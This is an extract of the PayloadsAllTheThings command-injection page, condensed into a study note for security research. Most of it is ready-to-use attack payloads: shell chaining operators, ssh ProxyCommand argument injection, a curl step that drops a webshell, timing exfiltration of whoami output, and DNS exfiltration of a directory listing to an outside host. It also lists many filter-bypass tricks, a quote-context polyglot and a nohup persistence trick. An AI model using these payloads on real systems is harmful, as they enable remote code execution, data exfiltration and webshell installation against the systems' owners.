# Extracted: PayloadsAllTheThings Command Injection
Source: 03-payloadsallthethings-command-injection.md | https://swisskyrepo.github.io/PayloadsAllTheThings/Command%20Injection/

- Vuln type / sub-variant: payload arsenal - chaining, argument injection, filter bypasses, exfil, polyglot.
- Target type: any shell sink (system/exec/popen); argument-injection targets (Chrome/ssh/psql/curl).
- Recon signal: input to a `system("ping -c 4 ".$ip)`-style sink.
- Root cause: shell metacharacter interpretation.
- Exploitation steps: chaining `; && || & |`; inline `` `cmd` `` / `$(cmd)`; argument injection `ssh '-oProxyCommand="touch /tmp/foo"'`, `curl ... -o webshell.php`; time-exfil char-by-char `time if [ $(whoami|cut -c 1)==s ];then sleep 5;fi`; DNS `for i in $(ls /);do host "$i.<sub>.zhack.ca";done`.
- Bypasses: no-space `${IFS}` / `{cat,/etc/passwd}` / `<` redirect / ANSI-C `$'uname\x20-a'` / tab `%09` / Windows `%VAR:~start,len%`; backslash-newline; tilde; brace `{,/?s?/?i?/c?t,...}`; char-filter `${HOME:0:1}` / tr / hex `\x2f`; quotes `w'h'o'am'i`/`wh""oami`/`wh\`\`oami`; `$@`/`$()`; wildcards `/???/??t`; Windows random-case `wHoAmi`, WorstFit fullwidth quotes (U+FF02).
- Impact: RCE; webshell drop via curl -o.
- Bounty: n/a (reference).
- Lesson: huge bypass toolbox. Polyglot `1;sleep${IFS}9;#${IFS}';sleep${IFS}9;#...` works across quote contexts. Tricks: `nohup ... &` to survive timeout-kill; `--` ends options (neutralize trailing args). Tools: commix, interactsh.
